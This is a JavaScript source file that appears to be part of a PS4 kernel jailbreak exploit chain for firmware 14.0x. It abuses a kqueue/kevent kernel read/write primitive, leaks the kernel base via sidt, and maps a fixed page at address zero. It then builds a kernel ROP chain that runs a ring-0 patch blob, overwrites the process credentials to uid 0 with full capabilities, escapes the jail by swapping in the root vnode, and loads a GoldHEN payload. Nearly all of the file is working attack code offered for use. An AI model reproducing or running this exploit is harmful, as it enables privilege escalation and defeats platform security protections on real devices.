/*
 * hx_path.js — the kevent/kqueue kernel-R/W path, with the kernel base
 * supplied by kbase_leak.js instead of the dead knote UAF.
 *
 * Fixes over the first cut:
 *  - kernel base is a real 16 KiB page from `sidt`, never a raw proc
 *    pointer and never a candidate probed with kread8 (that was circular);
 *  - the fake page is a MAP_FIXED page at address 0.  stage3 writes to
 *    absolute 0x10..0x808 because the -18 DMA filter reads that fixed
 *    user page; binding it to a JS ArrayBuffer silently wrote somewhere
 *    else;
 *  - kqueue/kevent/dynlib syscalls are in the host stub map;
 *  - the PKB patch blob runs from libc's executable tail in ring 0
 *    (SMEP is off on the PS4, the same trick afterglow's ring-0 bodies
 *    use) instead of being copied into read-only kernel padding with
 *    CR0.WP still set;
 *  - GoldHEN is actually started through afterglow's loadPayload once
 *    RWX mmap is open.
 */

import { int64 } from "./int64.js";
import { HX1400_TABLES } from "./sp_hx_tables.js";
import { initHxBridge, setHxKbase } from "./hx_kevent.js";
import * as hxKrw from "./sp_hx_krw.js";
import { sidtLeak, findLibc, i64, bigOf, alloc as kalloc } from "./kbase_leak.js";

const SYS = {
  open: 5,
  getpid: 20,
  getuid: 24,
  kqueue: 362,
  kevent: 363,
  mmap: 477,
  sysctl: 202,
  dynlib_get_list: 592,
  dynlib_get_info: 593,
  mprotect: 74,
};

const P = HX1400_TABLES.P;
const MAGIC = 0x4d4d524f4f544a31n;
const GIDENT = 0x31344b5052544f4fn;
const G = {
  PRAX: 21, PRDX: 22, PRDI: 23, SAVE: 18, REST: 19, CONT: 20,
  LDRAX: 26, ADDRAX: 27, STRAXRDX: 28, STRDIRAX: 29, POPRSP: 17,
  RET0: 15, TOUCH: 16, SLOT: 13,
};

function alloc(ctx, size) {
  return kalloc(ctx, size);
}

function stub(ctx, num) {
  if (ctx.stubAddr && ctx.stubAddr.has(num)) return ctx.stubAddr.get(num);
  /* afterglow's fallback: 48 c7 c0 <nr> 49 89 ca 0f 05 */
  const base = ctx.libkernelBase;
  if (!base) throw new Error("hx_path: no libkernel base for syscall " + num);
  for (let o = 0; o < 0x200000; o += 16) {
    const q = ctx.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (n === num) {
      if (ctx.stubAddr) ctx.stubAddr.set(num, base.add32(o));
      return base.add32(o);
    }
  }
  throw new Error("hx_path: no libkernel stub for syscall " + num);
}

function sc(ctx, num) {
  const args = Array.prototype.slice.call(arguments, 2);
  return ctx.callAddr(stub(ctx, num), args);
}

function isKptr(b) {
  return b !== 0n && (b >> 48n) === 0xffffn;
}

/* Read one qword from the kernel through the kevent primitive. */
function kread(ctx, kbase, addr) {
  return hxKrw.kread8(addr);
}

function kwrite(ctx, kbase, addr, val) {
  hxKrw.kwrite8(addr, val);
}

/* A kinfo_proc pointer from sysctl, exactly as before.  This is only a
 * seed for stage3 now, not a kernel base. */
function sysctlSeed(ctx, log) {
  try {
    const pid = sc(ctx, SYS.getpid).i32;
    if (pid <= 0) return null;

    const buf = alloc(ctx, 0x1000);
    const sz = alloc(ctx, 16);
    const oid = alloc(ctx, 32);
    buf.u8.fill(0);
    sz.dv.setUint32(0, 0x1000, true);
    sz.dv.setUint32(4, 0, true);
    oid.dv.setUint32(0, 1, true);   /* CTL_KERN */
    oid.dv.setUint32(4, 14, true);  /* KERN_PROC */
    oid.dv.setUint32(8, 1, true);   /* KERN_PROC_PID */
    oid.dv.setUint32(12, pid, true);

    const r = sc(ctx, SYS.sysctl, oid.addr, 4, buf.addr, sz.addr, 0, 0);
    log("HX-SYSCTL", "kern.proc.pid rc=" + r.i32 + " pid=" + pid);
    if (r.i32 !== 0) return null;

    const len = Math.min(sz.dv.getUint32(0, true), 0x1000);
    for (let o = 0; o + 8 <= len; o += 8) {
      const hi = buf.dv.getUint32(o + 4, true);
      const lo = buf.dv.getUint32(o, true);
      if (hi === 0xffffffff && lo > 0x80000000 && lo < 0xf0000000) {
        const v = (BigInt(hi >>> 0) << 32n) | BigInt(lo >>> 0);
        log("HX-SYSCTL", "kptr at +0x" + o.toString(16) + "=" + v.toString(16));
        return v;
      }
    }
  } catch (e) {
    log("HX-SYSCTL", "failed: " + (e.message || e));
  }
  return null;
}

/* Find our struct proc by walking the kinfo_proc copy and checking
 * p_pid at +0xb0 / +0xbc through the primitive. */
function findProc(ctx, kbase, log) {
  const pid = sc(ctx, SYS.getpid).i32;
  if (pid <= 0) return 0n;
  try {
    const buf = alloc(ctx, 0x1000);
    const sz = alloc(ctx, 16);
    const oid = alloc(ctx, 32);
    buf.u8.fill(0);
    sz.dv.setUint32(0, 0x1000, true);
    sz.dv.setUint32(4, 0, true);
    oid.dv.setUint32(0, 1, true);
    oid.dv.setUint32(4, 14, true);
    oid.dv.setUint32(8, 1, true);
    oid.dv.setUint32(12, pid, true);
    const r = sc(ctx, SYS.sysctl, oid.addr, 4, buf.addr, sz.addr, 0, 0);
    if (r.i32 !== 0) {
      log("HX-PROC", "sysctl rc=" + r.i32);
      return 0n;
    }
    const len = Math.min(sz.dv.getUint32(0, true), 0x1000);
    for (let o = 0; o + 8 <= len; o += 8) {
      const hi = buf.dv.getUint32(o + 4, true);
      const lo = buf.dv.getUint32(o, true);
      if (hi !== 0xffffffff || lo < 0x80000000) continue;
      const cand = (BigInt(hi >>> 0) << 32n) | BigInt(lo >>> 0);
      try {
        const a = Number(kread(ctx, kbase, cand + 0xb0n) & 0xffffffffn);
        const b = Number(kread(ctx, kbase, cand + 0xbcn) & 0xffffffffn);
        if (a === pid || b === pid) {
          log("HX-PROC", "proc=" + cand.toString(16) +
              " (kinfo +0x" + o.toString(16) + ", pid@" + (a === pid ? "0xb0" : "0xbc") + ")");
          return cand;
        }
      } catch (e) { /* not a proc pointer */ }
    }
  } catch (e) {
    log("HX-PROC", "failed: " + (e.message || e));
  }
  return 0n;
}

/* Walk allproc if sysctl's kinfo_proc has been sanitised.  p_list is a
 * LIST_ENTRY at offset 0, so the next proc is the first qword; p_pid is
 * at 0xb0 (0xbc on some builds). */
function findProcAllproc(ctx, kbase, off, log) {
  const pid = sc(ctx, SYS.getpid).i32;
  if (pid <= 0) return 0n;
  const rva = off && off.k_allproc !== undefined ? off.k_allproc : 0x1b28538;
  try {
    let proc = hxKrw.kread8(kbase + BigInt(rva));
    log("HX-PROC", "allproc head=0x" + proc.toString(16));
    for (let i = 0; i < 512 && isKptr(proc); i++) {
      const a = Number(hxKrw.kread8(proc + 0xb0n) & 0xffffffffn);
      const b = Number(hxKrw.kread8(proc + 0xbcn) & 0xffffffffn);
      if (a === pid || b === pid) {
        log("HX-PROC", "proc=" + proc.toString(16) +
            " (allproc, " + (a === pid ? "0xb0" : "0xbc") + ")");
        return proc;
      }
      const next = hxKrw.kread8(proc);
      if (!isKptr(next) || next === proc) break;
      proc = next;
    }
  } catch (e) {
    log("HX-PROC", "allproc walk failed: " + (e.message || e));
  }
  return 0n;
}

/* Clear the fake page before stage3.  The -18 filter expects the fixed
 * user page at 0, not an ArrayBuffer. */
function mapFixedZero(ctx, log) {
  const r = sc(ctx, SYS.mmap, i64(0n), 0x2000, 3, 0x1012, -1, 0);
  log("HX-PAGE", "mmap(0,MAP_FIXED) rc=" + r.i32 + " addr=" +
      "0x" + ((BigInt(r.hi >>> 0) << 32n) | BigInt(r.lo >>> 0)).toString(16));
  if (r.i32 === -1) return false;
  return r.lo === 0 && r.hi === 0;
}

function zeroPage(ctx) {
  for (let o = 0; o < 0x2000; o += 8) ctx.p.write8(i64(BigInt(o)), i64(0n));
}

/* Build the chain that saves the kernel context, `ret`s into a
 * position-independent ring-0 blob in the libc tail, writes the marker,
 * and restores. */
function runBlob(ctx, kbase, room, bytes, label, log) {
  if (!bytes || !bytes.length) { log("HX-PKB", label + " is empty"); return false; }

  const roomI = i64(room);
  for (let i = 0; i < bytes.length; i++) ctx.p.write1(roomI.add32(i), bytes[i]);
  log("HX-PKB", label + ": " + bytes.length + " bytes at userland executable 0x" + room.toString(16));

  const kaG = (i) => kbase + BigInt(P[i]);
  const PAGE = 0n;
  let idx = 0;
  const c8 = (v) => {
    ctx.p.write8(i64(PAGE + 0x1000n + BigInt(idx) * 8n), i64(v));
    idx++;
  };

  /* save context */
  c8(kaG(G.PRDI)); c8(PAGE + 0x1700n); c8(kaG(G.SAVE));
  /* enter PKB in ring 0; its own prologue turns WP off and its final
     `ret` comes back to the next slot */
  c8(room);
  /* marker */
  c8(kaG(G.PRAX)); c8(MAGIC);
  c8(kaG(G.PRDI)); c8(PAGE + 0x1680n); c8(kaG(G.STRDIRAX)); c8(0n);
  /* continuation = saved rip - 0x78 */
  c8(kaG(G.PRAX)); c8(PAGE + 0x1700n + 16n); c8(kaG(G.LDRAX)); c8(0n);
  c8(kaG(G.PRDX)); c8(-120n & 0xffffffffffffffffn); c8(kaG(G.ADDRAX)); c8(0n);
  c8(kaG(G.PRDI)); c8(PAGE + 0x1700n + 8n); c8(kaG(G.STRDIRAX)); c8(0n);
  c8(kaG(G.PRAX)); c8(kaG(G.CONT));
  c8(kaG(G.PRDI)); c8(PAGE + 0x1700n); c8(kaG(G.STRDIRAX)); c8(0n);
  c8(kaG(G.PRDI)); c8(PAGE + 0x1700n); c8(kaG(G.REST));

  ctx.p.write8(i64(PAGE + 0x1680n), i64(0n));
  const ok = hxKrw.fireChain(PAGE + 0x1000n);
  const marker = (() => {
    const q = ctx.p.read8(i64(PAGE + 0x1680n));
    return (BigInt(q.hi >>> 0) << 32n) | BigInt(q.low >>> 0);
  })();
  log("HX-PKB", "fire=" + (ok ? "OK" : "MISS") + " marker=0x" + marker.toString(16));
  return marker === MAGIC;
}

/* Is RWX mmap open? */
function rwxOpen(ctx) {
  const m = sc(ctx, SYS.mmap, i64(0n), 0x4000, 3, 0x1002, -1, 0);
  if (m.i32 === -1) return false;
  const p = (BigInt(m.hi >>> 0) << 32n) | BigInt(m.lo >>> 0);
  const r = sc(ctx, SYS.mprotect, i64(p), 0x4000, 7).i32;
  if (r === 0) return true;
  return false;
}

export async function runHxPath(ctx, off, params, state, mark, ag) {
  const log = (tag, msg) => mark(tag, msg);
  log("HX", "kevent path entered: resolving libc");
  /* Used by jb.js to choose "refresh" rather than "restart" when the
     failure happened before anything in the kernel was touched. */
  if (state) state.hxTouched = false;

  /* ---- 1. kernel base ------------------------------------------------ */
  let leak = null;
  let kbase = null;

  const forced = params.get("kbase");
  let forcedBase = false;
  if (forced && forced !== "idt") {
    try {
      kbase = BigInt(forced);
      forcedBase = true;
      log("HX-KBASE", "forced from ?kbase=" + kbase.toString(16));
    } catch (e) { /* fall through */ }
  }

  if (!kbase) {
    const knownLibc = ag && ag.afterglowLibc ? ag.afterglowLibc() : null;
    leak = sidtLeak(ctx, off, log, knownLibc);
    if (leak) {
      kbase = leak.kbase;
      if (params.get("kbase") === "idt") {
        log("HX-KBASE", "diagnostic only (sidt); stopping before any kernel write");
        return false;
      }
    }
  }

  if (!kbase && state && state.afterglow && state.afterglow.base) {
    kbase = bigOf(state.afterglow.base);
    log("HX-KBASE", "carried from afterglow state: 0x" + kbase.toString(16));
  }

  /* The bridge can be created with no base: armRootKq() and stage3()
     only use the fixed page and the syscall stubs.  If sidt was rejected
     (fixed direct-map IDTR), stage3's returned kernel pointer is the
     other bootstrap: it is the real filterops/knote object, and its
     offset from the image is P[SLOT] (stage4 already uses that value,
     with a -8 adjustment for the fake table). */
  initHxBridge(ctx, kbase ? i64(kbase) : null);
  if (kbase) {
    setHxKbase(i64(kbase));
    log("HX-KBASE", "bridge base=0x" + kbase.toString(16));
  } else {
    log("HX-KBASE", "no base yet; using stage3's kernel pointer");
  }

  if (!mapFixedZero(ctx, log)) {
    log("HX-FAIL", "could not map the fixed page at 0; stage3 writes 0x10..0x808");
    return false;
  }
  zeroPage(ctx);
  hxKrw.bindPage(0n);

  /* ---- 3. root kqueue + plant --------------------------------------- */
  let seed = null;
  const forcedSeed = params.get("seed");
  if (forcedSeed) {
    try {
      seed = BigInt(forcedSeed);
      log("HX", "stage3 seed forced from ?seed=0x" + seed.toString(16));
    } catch (e) { /* fall through */ }
  }
  if (!seed) seed = sysctlSeed(ctx, log);
  const prison0Rva = off && off.k_prison0 !== undefined ? off.k_prison0 : 0x111fa18;
  if (!seed && kbase) {
    seed = kbase + BigInt(prison0Rva);
    log("HX", "no sysctl kptr; using kbase+prison0 as the stage3 kernel address " +
        "(override with ?seed=0x...)");
  }
  if (!seed) {
    log("HX-FAIL", "stage3 needs a kernel address and sysctl returned none; " +
        "pass ?seed=0x...");
    return false;
  }
  log("HX", "stage3 seed=0x" + seed.toString(16));

  const rootKq = hxKrw.armRootKq();
  log("HX", "rootKq=" + rootKq);

  /* stage3 plants a pointer through kevent; from here on a failure may
     have touched kernel state even if it threw on verification. */
  if (state) state.hxTouched = true;
  const kva2 = hxKrw.stage3(seed);
  log("HX", "stage3 kva2=0x" + kva2.toString(16) +
      (kva2 === seed ? " (echo)" : " (changed — filter read/copied)"));

  /* Cross-check the two independent sources.  If sidt produced a base,
     stage3's pointer gives a second reading; they must agree before a
     wrong base is allowed to build stage4's ROP chain.  If sidt was
     rejected (fixed direct-map IDTR), stage3 is the only source. */
  let stageKb = null;
  if (kva2 !== seed) {
    const slot = BigInt(P[G.SLOT]);
    const valid = (b) =>
      (b >> 48n) === 0xffffn &&
      (b >> 32n) === 0xffffffffn &&
      b >= 0xffffffff80000000n && b < 0xffffffffe0000000n &&
      (b & 0x3fffn) === 0n;
    for (const adj of [0n, 8n, -8n]) {
      const kb = kva2 - (slot + adj);
      if (!valid(kb)) continue;
      stageKb = kb;
      log("HX-KBASE", "stage3 suggests kbase=0x" + kb.toString(16) +
          " (slot " + (adj === 0n ? "P[SLOT]" : (adj > 0n ? "P[SLOT]+8" : "P[SLOT]-8")) + ")");
      break;
    }
  }

  if (!forcedBase && kbase && stageKb && kbase !== stageKb) {
    log("HX-KBASE", "sidt base=0x" + kbase.toString(16));
    log("HX-KBASE", "stage3 base=0x" + stageKb.toString(16));
    log("HX-FAIL", "sidt/stage3 disagree; try ?kbase=0x" + stageKb.toString(16));
    return false;
  }
  if (!kbase && stageKb) {
    kbase = stageKb;
    setHxKbase(i64(kbase));
    log("HX-KBASE", "using stage3-derived base 0x" + kbase.toString(16));
  }
  if (!kbase) {
    log("HX-FAIL", "stage3 gave no usable pointer (echo or outside the image); " +
        "pass ?kbase=0x... or a different ?seed=0x...");
    return false;
  }

  const targetFd = sc(ctx, SYS.kqueue).i32;
  log("HX", "targetFd=" + targetFd);
  hxKrw.stage4(kva2, targetFd);

  /* ---- 4. verify and jailbreak -------------------------------------- */
  const magic = hxKrw.kread8(kbase);
  log("HX-KREAD", "kbase[0]=0x" + magic.toString(16));
  if ((magic & 0xffffffffn) !== 0x464c457fn) {
    log("HX-FAIL", "kbase does not have ELF magic — wrong idt rva; stopping before writes");
    return false;
  }

  let proc = findProc(ctx, kbase, log);
  if (!proc) proc = findProcAllproc(ctx, kbase, off, log);
  if (proc) {
    const ucred = hxKrw.kread8(proc + 0x40n);
    const uidNow = sc(ctx, SYS.getuid).i32;
    const crUid = isKptr(ucred)
      ? Number(hxKrw.kread8(ucred + 0x04n) & 0xffffffffn)
      : -1;
    log("HX", "ucred=0x" + ucred.toString(16) + " cr_uid=" + crUid +
        " (getuid=" + uidNow + ")");
    if (isKptr(ucred) && (crUid === uidNow || crUid === 0)) {
      kwrite(ctx, kbase, ucred + 0x04n, 0n);              /* cr_uid/ruid */
      kwrite(ctx, kbase, ucred + 0x08n, 0n);
      kwrite(ctx, kbase, ucred + 0x0cn, 0n);
      kwrite(ctx, kbase, ucred + 0x10n, 1n);              /* cr_ngroups */
      kwrite(ctx, kbase, ucred + 0x14n, 0n);
      const prison0 = hxKrw.kread8(kbase + BigInt(prison0Rva));
      if (isKptr(prison0)) {
        kwrite(ctx, kbase, ucred + 0x30n, prison0);
      } else {
        log("HX", "prison0 read is not a kernel pointer: 0x" + prison0.toString(16));
      }
      kwrite(ctx, kbase, ucred + 0x60n, 0xffffffffffffffffn);
      kwrite(ctx, kbase, ucred + 0x68n, 0xffffffffffffffffn);

      const fdt = hxKrw.kread8(proc + 0x48n);
      const rootvnodeRva = off && off.k_rootvnode !== undefined ? off.k_rootvnode : 0x2136e90;
      const rootvnode = hxKrw.kread8(kbase + BigInt(rootvnodeRva));
      if (isKptr(fdt) && isKptr(rootvnode)) {
        kwrite(ctx, kbase, fdt + 0x10n, rootvnode);
        kwrite(ctx, kbase, fdt + 0x18n, rootvnode);
      }
      const uid = sc(ctx, SYS.getuid).i32;
      log("HX", "uid after jailbreak: " + uid);
      if (uid === 0) log("HX", "jailbroken via kevent path");
    } else if (isKptr(ucred)) {
      log("HX", "ucred cr_uid does not match getuid; refusing to patch credentials");
    }
  }

  /* ---- 5. kernel patches (PKB) and GoldHEN -------------------------- */
  let patched = false;
  if (!rwxOpen(ctx)) {
    /* If the base was forced (sidt skipped), find libc only for its
       executable tail, so the patch set can still run. */
    if (!leak || !leak.room) {
      try {
        const lib = findLibc(ctx, log);
        if (lib) leak = { room: lib.room };
      } catch (e) {
        log("HX-PKB", "libc lookup for the tail failed: " + (e.message || e));
      }
    }
    if (leak && leak.room) {
      /* Prefer the firmware's own patch set: patchset-1404.bin is
         position independent and ends in `ret`, so the same ROP slot
         that used to take the 14.00 PKB can take it. */
      let blob = null;
      let label = "patchset";
      try {
        const fw = (ctx.fw || "14.04").replace(".", "");
        const r = await fetch("patchset-" + fw + ".bin");
        if (r.ok) {
          blob = new Uint8Array(await r.arrayBuffer());
          label = "patchset-" + fw + ".bin";
        } else {
          log("HX-PKB", "patchset-" + fw + ".bin not served (" + r.status + ")");
        }
      } catch (e) {
        log("HX-PKB", "patchset fetch failed: " + (e.message || e));
      }

      if (!blob) {
        /* The bundled PKB carries 14.00/14.02 write offsets.  On 14.04
           those can land on the wrong instructions, so only use it when
           the operator asks for it with ?pkb=1. */
        if (params.get("pkb") === "1") {
          const pkbHex = HX1400_TABLES.PKB;
          if (pkbHex) {
            blob = new Uint8Array(pkbHex.length / 2);
            for (let i = 0; i < pkbHex.length; i += 2)
              blob[i / 2] = parseInt(pkbHex.substr(i, 2), 16);
            label = "PKB(14.04 corrected, forced)";
          }
        } else {
          log("HX-PKB", "no patchset for this firmware; not using the 14.00 PKB " +
              "(append ?pkb=1 to force it)");
        }
      }

      if (blob) {
        try {
          patched = runBlob(ctx, kbase, leak.room, blob, label, log);
        } catch (e) {
          log("HX-PKB", "failed: " + (e.message || e));
        }
      } else {
        log("HX-PKB", "no patch blob available");
      }
    } else {
      log("HX-PKB", "no libc executable room for the patch blob");
    }
    if (patched) {
      log("HX", "RWX after patches: " + rwxOpen(ctx));
    } else if (rwxOpen(ctx)) {
      patched = true;
      log("HX", "RWX is open even though the chain marker missed; continuing");
    }
  } else {
    patched = true;
    log("HX", "RWX already open");
  }

  let loaded = false;
  if (patched && ag && ag.loadPayload) {
    const payloadFile = params.get("payload") || "goldhen.bin";
    try {
      loaded = await ag.loadPayload(payloadFile);
      log("HX", payloadFile + " loadPayload=" + loaded);
    } catch (e) {
      log("HX", payloadFile + " loadPayload failed: " + (e.message || e));
    }
  }

  if (state) {
    state.afterglow = {
      base: i64(kbase),
      curproc: proc ? i64(proc) : null,
      payload: loaded,
      defused: true,
    };
  }

  return !!(proc || patched || loaded);
}
